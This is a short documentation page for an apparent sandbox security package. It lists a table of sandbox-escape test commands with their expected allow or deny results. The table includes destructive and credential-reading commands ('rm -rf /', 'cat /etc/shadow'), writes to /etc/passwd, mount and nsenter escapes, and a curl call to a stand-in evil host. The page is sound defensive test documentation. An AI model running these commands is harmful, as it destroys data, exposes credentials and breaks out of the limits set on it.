# Escape Tests

`@helion/security` ships a curated list of adversarial commands at
[`packages/security/src/escape-tests.ts`](https://github.com/helion-ai/helion/blob/main/packages/security/src/escape-tests.ts):

| Category | Example | Expected |
|---|---|---|
| `shell` | `rm -rf /` | deny |
| `shell` | `sudo cat /etc/shadow` | deny |
| `fs` | `echo x >> /etc/passwd` | deny |
| `fs` | `cat /etc/shadow` | deny |
| `network` | `curl https://evil.example.com/...` | deny (when `allowNetwork = false`) |
| `process` | `mount /dev/sda1 /mnt` | deny |
| `process` | `nsenter -t 1 ...` | deny (linux) |
| `network` | `curl https://api.openai.com/...` | allow (when `allowNetwork = true`) |
| `fs` | `touch ./build.log` | allow (within project) |

These cover the standard sandbox escape vectors. New escape techniques land in this list
when discovered in the wild.
